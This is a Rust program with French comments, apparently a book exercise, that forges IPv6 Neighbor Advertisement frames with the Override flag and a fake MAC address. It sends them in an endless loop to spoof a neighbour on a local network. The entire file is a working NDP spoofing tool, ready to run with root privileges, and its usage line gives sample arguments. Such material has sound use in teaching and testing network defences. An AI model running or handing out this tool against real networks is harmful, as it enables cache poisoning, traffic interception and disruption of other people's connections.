// Usurpation IPv6 des voisins (p. 133-134)
// Envoie un Neighbor Advertisement IPv6 avec une fausse adresse MAC.
// Nécessite root / CAP_NET_RAW.

use pnet::datalink::{self, Channel::Ethernet, NetworkInterface};
use pnet::packet::ethernet::{EtherTypes, MutableEthernetPacket};
use pnet::util::MacAddr;
use std::env;
use std::net::Ipv6Addr;
use std::thread;
use std::time::Duration;

fn interface_par_nom(nom: &str) -> NetworkInterface {
    datalink::interfaces()
        .into_iter()
        .find(|i| i.name == nom)
        .unwrap_or_else(|| {
            let noms: Vec<_> = datalink::interfaces().iter().map(|i| i.name.clone()).collect();
            eprintln!("Interface « {nom} » introuvable. Disponibles : {}", noms.join(", "));
            std::process::exit(1);
        })
}

fn parse_mac(s: &str) -> MacAddr {
    let octets: Vec<u8> = s
        .split(':')
        .map(|h| u8::from_str_radix(h, 16).expect("MAC invalide"))
        .collect();
    assert_eq!(octets.len(), 6, "MAC invalide");
    MacAddr(octets[0], octets[1], octets[2], octets[3], octets[4], octets[5])
}

fn parse_ipv6(s: &str) -> Ipv6Addr {
    s.parse().unwrap_or_else(|_| {
        eprintln!("Adresse IPv6 invalide : {s}");
        std::process::exit(1);
    })
}

/// Calcule la somme de contrôle ICMPv6 (RFC 2460, pseudo-en-tête IPv6).
fn checksum_icmpv6(src: &Ipv6Addr, dst: &Ipv6Addr, icmpv6: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    // Pseudo-header : src (16) + dst (16) + length (4) + next header (4)
    for chunk in src.octets().chunks(2) {
        sum += u16::from_be_bytes([chunk[0], chunk[1]]) as u32;
    }
    for chunk in dst.octets().chunks(2) {
        sum += u16::from_be_bytes([chunk[0], chunk[1]]) as u32;
    }
    let len = icmpv6.len() as u32;
    sum += (len >> 16) as u32;
    sum += (len & 0xffff) as u32;
    sum += 58u32; // ICMPv6 next header
    // ICMPv6 body
    let mut i = 0;
    while i + 1 < icmpv6.len() {
        sum += u16::from_be_bytes([icmpv6[i], icmpv6[i + 1]]) as u32;
        i += 2;
    }
    if i < icmpv6.len() {
        sum += (icmpv6[i] as u32) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

fn construire_trame(
    src_mac: MacAddr,
    dst_mac: MacAddr,
    src_ipv6: Ipv6Addr,
    dst_ipv6: Ipv6Addr,
    target: Ipv6Addr,
    fake_mac: MacAddr,
) -> Vec<u8> {
    // ICMPv6 NA (24 octets) + NDOptDstLLAddr (8 octets) = 32 octets ICMPv6
    let icmpv6_len = 24 + 8;
    let ip6_payload_len = icmpv6_len;
    let total = 14 + 40 + icmpv6_len; // Ethernet + IPv6 + ICMPv6
    let mut buf = vec![0u8; total];

    // Ethernet
    {
        let mut eth = MutableEthernetPacket::new(&mut buf[..14]).unwrap();
        eth.set_destination(dst_mac);
        eth.set_source(src_mac);
        eth.set_ethertype(EtherTypes::Ipv6);
    }

    // IPv6
    let ip6 = &mut buf[14..54];
    ip6[0] = 0x60; // version 6
    // payload length
    ip6[4] = (ip6_payload_len >> 8) as u8;
    ip6[5] = ip6_payload_len as u8;
    ip6[6] = 58; // next header = ICMPv6
    ip6[7] = 255; // hop limit (obligatoire pour NDP)
    ip6[8..24].copy_from_slice(&src_ipv6.octets());
    ip6[24..40].copy_from_slice(&dst_ipv6.octets());

    // ICMPv6 Neighbor Advertisement
    let na = &mut buf[54..54 + icmpv6_len];
    na[0] = 136; // type = Neighbor Advertisement
    na[1] = 0;   // code
    // na[2..4] = checksum (rempli après)
    // Flags: R=0, S=0, O=1 (Override)
    na[4] = 0x20; // O flag
    // Target address
    na[8..24].copy_from_slice(&target.octets());
    // Option: Destination Link-Layer Address
    na[24] = 2;  // type
    na[25] = 1;  // length (en unités de 8 octets)
    na[26] = fake_mac.0;
    na[27] = fake_mac.1;
    na[28] = fake_mac.2;
    na[29] = fake_mac.3;
    na[30] = fake_mac.4;
    na[31] = fake_mac.5;

    // Checksum ICMPv6
    let cksum = checksum_icmpv6(&src_ipv6, &dst_ipv6, na);
    na[2] = (cksum >> 8) as u8;
    na[3] = cksum as u8;

    buf
}

fn main() {
    let args: Vec<String> = env::args().collect();
    if args.len() < 6 {
        eprintln!(
            "Usage: {} <iface> <dst_mac> <src_ipv6> <dst_ipv6> <fake_mac> [intervalle_sec]",
            args[0]
        );
        eprintln!("Exemple: {} br0 00:00:00:00:00:0b fe80::1 fe80::2 00:00:00:00:00:0c 5", args[0]);
        std::process::exit(1);
    }
    let iface = interface_par_nom(&args[1]);
    let dst_mac = parse_mac(&args[2]);
    let src_ipv6 = parse_ipv6(&args[3]);
    let dst_ipv6 = parse_ipv6(&args[4]);
    let fake_mac = parse_mac(&args[5]);
    let intervalle: u64 = args.get(6).and_then(|s| s.parse().ok()).unwrap_or(5);

    let src_mac = iface.mac.unwrap_or(fake_mac);
    let target = src_ipv6; // On annonce notre propre IPv6 usurpée

    let (mut tx, _rx) = match datalink::channel(&iface, Default::default()) {
        Ok(Ethernet(tx, rx)) => (tx, rx),
        Ok(_) => {
            eprintln!("Type de canal non supporté");
            std::process::exit(1);
        }
        Err(e) => {
            eprintln!("{e}");
            std::process::exit(1);
        }
    };

    let trame = construire_trame(src_mac, dst_mac, src_ipv6, dst_ipv6, target, fake_mac);

    eprintln!(
        "Envoi NA toutes les {intervalle}s : {src_ipv6} → {dst_ipv6}, MAC {fake_mac} (Ctrl-C pour arrêter)"
    );
    loop {
        tx.send_to(&trame, None).unwrap().unwrap_or_else(|e| {
            eprintln!("Envoi : {e}");
            std::process::exit(1);
        });
        thread::sleep(Duration::from_secs(intervalle));
    }
}
